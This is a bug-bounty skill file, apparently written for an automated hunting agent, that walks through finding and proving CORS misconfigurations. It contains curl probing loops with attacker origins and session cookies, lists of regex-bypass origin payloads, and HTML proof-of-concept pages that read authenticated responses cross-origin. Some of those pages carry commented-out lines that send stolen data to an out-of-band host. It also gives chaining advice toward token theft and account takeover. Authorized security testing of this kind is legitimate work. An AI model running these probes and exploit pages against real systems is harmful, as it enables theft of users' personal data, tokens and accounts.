---
name: hunt-cors
description: "Hunt CORS Misconfiguration — origin-reflection with credentials, null-origin trust, subdomain-regex bypass (unanchored vs unescaped-dot vs prefix-only), pre-flight (OPTIONS) gating bypass, postMessage origin checks. High only when an attacker-controlled origin can perform a CREDENTIALED cross-origin read of sensitive data and you have proven it in a browser. Use when testing API endpoints, SPAs, or any app emitting Access-Control-* headers."
report_count: 19
sources: hackerone_public
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Any endpoint returning Access-Control-Allow-Origin header"
  - "API endpoints: /api/*, /v1/*, /graphql"
  - "Profile/account: /api/me, /api/profile, /api/user, /api/session"
  - "Secrets/tokens: /api/tokens, /api/keys, /api/csrf"
  - "Financial: /api/balance, /api/transactions"
requires:
  - "endpoint that (a) requires a session cookie AND (b) returns PII, tokens, or secrets in body"
skip_if:
  - "target serves only static content with no authenticated API"
related_skills:
  hunt-csrf: "CORS credential-read + CSRF token theft = forged state changes"
  hunt-xss: "XSS on trusted subdomain → host CORS PoC from trusted origin"
  hunt-subdomain: "dangling trusted subdomain → takeover → host PoC there"
  hunt-dom: "postMessage loose origin check → DOM XSS / client auth bypass"
  hunt-tls-network: "trusted insecure (http://) origin → MITM-based CORS read"

## CONTEXT

- CORS pays High ONLY when attacker-controlled origin performs CREDENTIALED cross-origin read of sensitive data, proven in browser
- `ACAO: *` CANNOT be combined with credentials — browser blocks it; wildcard-only is NOT credential-exploitable
- `ACAC: true` alone proves nothing — must pair with reflected attacker origin AND readable body
- curl does NOT enforce CORS — curl showing reflected headers proves nothing; browser PoC is mandatory
- `evil.target.com` reflecting is NOT automatically a bug — it's in-scope by design unless you control it
- Regex bypass payload must match the SPECIFIC flaw class — wrong class = false negative

## GRAPH

### 1. DISCOVER_CORS_ENDPOINTS
type: act
action: "Probe API endpoints for CORS headers using GET with attacker Origin"
run: |
  while read url; do
    result=$(curl -s -D - -o /dev/null "$url" \
      -H "Origin: https://evil.com" \
      -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
    [ -n "$result" ] && echo "=== $url ===" && echo "$result"
  done < recon/$TARGET/api-endpoints.txt
  # Bulk check:
  cat recon/$TARGET/live-hosts.txt | awk '{print $1}' | \
    httpx -H "Origin: https://evil.com" -match-string "access-control-allow-origin"
note: "Use GET not -I (HEAD) — some servers only emit CORS on GET"
pass: "at least one endpoint returns Access-Control headers" → 2. REFLECT_ANY_ORIGIN
fail: "no CORS headers on any endpoint" → 9. POSTMESSAGE_CHECK

### 2. REFLECT_ANY_ORIGIN
type: probe
action: "Test if server reflects arbitrary attacker origin with credentials"
run: |
  curl -s -D - -o /dev/null "https://$TARGET/$ENDPOINT" \
    -H "Origin: https://evil.com" \
    -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"
  # VULNERABLE (High): ACAO: https://evil.com + ACAC: true
  # NOT exploitable: ACAO: * (browser blocks creds read)
  # NOT exploitable: no ACAC header
pass: "ACAO reflects https://evil.com AND ACAC: true" → 7. BROWSER_POC_REFLECT
fail: "ACAO: * or no reflection or no ACAC" → 3. NULL_ORIGIN

### 3. NULL_ORIGIN
type: probe
action: "Test if server trusts null origin with credentials"
run: |
  curl -s -D - -o /dev/null "https://$TARGET/$ENDPOINT" \
    -H "Origin: null" \
    -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"
  # Looking for: ACAO: null + ACAC: true
pass: "ACAO: null AND ACAC: true" → 8. BROWSER_POC_NULL
fail: "null not reflected or no ACAC" → 4. REGEX_BYPASS

### 4. REGEX_BYPASS
type: probe
action: "Test subdomain regex bypass — match payload to the specific flaw class"
run: |
  for ORIGIN in \
    "https://evil.target.com" \
    "https://eviltarget.com" \
    "https://x.target.com.evil.com" \
    "https://target.com.evil.com" \
    "https://target.com%60.evil.com" \
    "http://target.com"; do
    RESULT=$(curl -s -D - -o /dev/null "https://$TARGET/$ENDPOINT" \
      -H "Origin: $ORIGIN" \
      -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
    echo "[$ORIGIN] -> ${RESULT:-no CORS}"
  done
note: "Regex flaw classes: missing-dot-separator (eviltarget.com), missing-end-anchor (x.target.com.evil.com), prefix-only (target.com.evil.com), unescaped-dot (evilZtargetZcom). Real only if reflected origin is REGISTERABLE by attacker + ACAC: true"
pass: "a registerable attacker origin reflected with ACAC: true" → 7. BROWSER_POC_REFLECT
fail: "no attacker-registerable origin reflected" → 5. INSECURE_SCHEME

### 5. INSECURE_SCHEME
type: probe
action: "Test if server trusts http:// (insecure) origins with credentials"
run: |
  curl -s -D- -o/dev/null "https://$TARGET/$ENDPOINT" \
    -H "Origin: http://sub.$TARGET" -H "Cookie: $SESSION_COOKIE" | grep -i access-control
note: "Real only if MITM can occupy that http origin (no HSTS-preload). Pair with hunt-tls-network"
pass: "http:// origin reflected with ACAC: true" → 7. BROWSER_POC_REFLECT
fail: "not reflected" → 6. PREFLIGHT_BYPASS

### 6. PREFLIGHT_BYPASS
type: probe
action: "Test if pre-flight authorizes arbitrary methods/headers for attacker origin"
run: |
  curl -s -D - -o /dev/null -X OPTIONS "https://$TARGET/$ENDPOINT" \
    -H "Origin: https://evil.com" \
    -H "Access-Control-Request-Method: PUT" \
    -H "Access-Control-Request-Headers: x-custom-auth, content-type" \
    | grep -i "access-control"
  # Vulnerable: ACAO reflects evil.com + ACAC:true +
  #   Access-Control-Allow-Methods: PUT + Access-Control-Allow-Headers: x-custom-auth
note: "Also test the actual GET/POST directly — never assume preflight result equals real-request result"
pass: "attacker origin authorized for state-changing methods with ACAC" → 7. BROWSER_POC_REFLECT
fail: "no bypass" → 9. POSTMESSAGE_CHECK

### 7. BROWSER_POC_REFLECT
type: probe
action: "Prove credentialed cross-origin read in a real browser"
run: |
  # Host this on attacker-controlled origin, open while logged into target:
  cat <<'HTML' > /tmp/cors_poc.html
  <!doctype html><body><pre id="out"></pre>
  <script>
  fetch("https://TARGET/ENDPOINT", {credentials: "include"})
    .then(r => r.text())
    .then(d => {
      document.getElementById("out").innerText = d;
      // OOB: fetch("https://OOB-ID.oastify.com/?d="+encodeURIComponent(d));
    })
    .catch(e => document.getElementById("out").innerText = "BLOCKED: " + e);
  </script></body>
  HTML
  # Open in browser logged into target. If body appears → CORS read confirmed.
  # If BLOCKED/TypeError → browser refused read → NOT a valid finding.
pass: "authed response body readable from attacker origin" → 11. WRITE_FINDING_HIGH
fail: "BLOCKED / TypeError" → 10. NOT_VULNERABLE
note: "curl does NOT enforce CORS. ONLY a browser PoC proves impact"

### 8. BROWSER_POC_NULL
type: probe
action: "Prove null-origin credentialed read via sandboxed iframe"
run: |
  cat <<'HTML' > /tmp/cors_null_poc.html
  <!doctype html><body>
  <iframe sandbox="allow-scripts" srcdoc='
    <script>
      fetch("https://TARGET/ENDPOINT", {credentials: "include"})
        .then(r => r.text())
        .then(d => parent.postMessage(d, "*"));
    &lt;/script&gt;'></iframe>
  <script>
  window.addEventListener("message", e => {
    console.log("NULL-ORIGIN READ:", e.data);
    // fetch("https://OOB-ID.oastify.com/?d="+encodeURIComponent(e.data));
  });
  </script></body>
  HTML
note: "sandbox iframe without allow-same-origin sends Origin: null. Alternative emitters: data:/blob: document, or 302 redirect chain"
pass: "authed body readable via null origin" → 11. WRITE_FINDING_HIGH
fail: "blocked" → 10. NOT_VULNERABLE

### 9. POSTMESSAGE_CHECK
type: probe
action: "Find postMessage handlers with missing/loose origin validation"
run: |
  grep -rEn "addEventListener\(['\"]message" recon/$TARGET/ --include="*.js" \
    | grep -v "\.origin"
  # Audit each hit: weak checks to flag:
  #   .indexOf("target.com") > -1    ← "target.com.evil.com" passes
  #   .endsWith("target.com")        ← "eviltarget.com" passes
  #   startsWith("https://target")   ← "https://target.evil.com" passes
  #   no check at all
pass: "handler processes event.data without strict origin allowlist" → 12. WRITE_FINDING_POSTMESSAGE
fail: "all handlers validate origin correctly" → 10. NOT_VULNERABLE
note: "postMessage is a separate class from HTTP CORS — impact is DOM-side (XSS, client-side auth bypass). See hunt-dom"

### 10. NOT_VULNERABLE
type: report
severity: none
action: "No exploitable CORS misconfiguration confirmed. Record in brain."

### 11. WRITE_FINDING_HIGH
type: report
severity: High
title: "CORS Misconfiguration — credentialed cross-origin read on {endpoint}"
evidence:
  - "browser screenshot/console showing authed response body read from attacker origin"
  - "curl request+response showing reflected ACAO + ACAC: true"
  - "HTML PoC file"
  - "OOB interaction at oastify showing exfiltrated data (for headless contexts)"
severity_guide: |
  Reflects attacker origin + creds + sensitive body, browser-proven: High
  Pre-flight authorizes attacker-origin state change on sensitive action: High
  Null-origin + sensitive authed body, browser-proven: Medium-High
  Subdomain-takeover/XSS-assisted credentialed read: High/Critical
  Reflects origin, no credentials / non-sensitive: Low-Informational
  ACAO: * only (no creds possible): Informational unless data is secret

### 12. WRITE_FINDING_POSTMESSAGE
type: report
severity: Medium
title: "postMessage Origin Validation Bypass on {handler}"
evidence:
  - "JS source showing handler without origin check"
  - "PoC page sending crafted message from attacker origin"
  - "screenshot of DOM impact (XSS, auth bypass)"

## PAYLOADS

### regex_bypass_origins
context: "Subdomain regex bypass payloads — match to flaw class"
values: |
  Missing dot separator:  https://eviltarget.com
  Missing end-anchor $:   https://x.target.com.evil.com
  Prefix-only no $:       https://target.com.evil.com
  Unescaped dot:          https://evilZtargetZcom (Z = any char)
  Special chars:          https://target.com%60.evil.com
  Insecure scheme:        http://target.com

### automation_triage
context: "Automated triage tools — leads only, never the proof"
values: |
  corsy -u https://$TARGET -t 10 --headers "Cookie: $SESSION_COOKIE"
  nuclei -u https://$TARGET -t http/misconfiguration/cors/

## VALIDATION

Before reporting, answer ALL:

1. **Browser proof mandatory.** curl reflecting a header is NOT exploitation. Show screenshot/console log of authed body read from evil.com. If fetch throws BLOCKED, you have nothing.
2. **ACAO: * + credentials = not a finding.** Browsers block it. Only pursue wildcard if data is sensitive unauthenticated (usually Low).
3. **ACAC: true alone proves nothing** — must pair with reflected origin AND successful readable cross-origin body.
4. **Match regex class to payload.** Do not submit target.com.evil.com against end-anchored escaped-dot regex.
5. **evil.target.com reflecting is not a bug** unless you can control a *.target.com host.
6. **Sensitive data requirement.** Readable /api/health is not High. Tie the read to PII, tokens, secrets, or financial data.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Reflects attacker origin + creds | Read /api/me, /api/tokens, /api/csrf | PII + token + CSRF-token theft → often ATO |
| Reflects origin + reads CSRF token | hunt-csrf: steal token → forge state change | CSRF on CSRF-protected forms |
| Pre-flight allows arbitrary method/header | Drive authed PUT/DELETE from evil origin | Cross-origin state change |
| Trusted subdomain has XSS | hunt-xss → run PoC from trusted origin | Reliable credentialed read |
| Dangling trusted subdomain | hunt-subdomain takeover → host PoC there | Full credentialed read |
| postMessage no/loose origin check | hunt-dom: inject iframe, send crafted message | DOM XSS / client auth bypass |
